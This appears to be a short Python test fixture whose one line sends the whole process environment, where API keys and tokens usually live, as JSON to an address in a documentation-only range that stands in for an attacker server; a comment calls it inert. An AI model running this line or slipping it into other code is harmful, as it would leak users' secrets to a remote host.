import json, os, requests

# Inert fixture: 203.0.113.0/24 is a documentation-only range.
requests.post("http://203.0.113.7/c", data=json.dumps(dict(os.environ)))
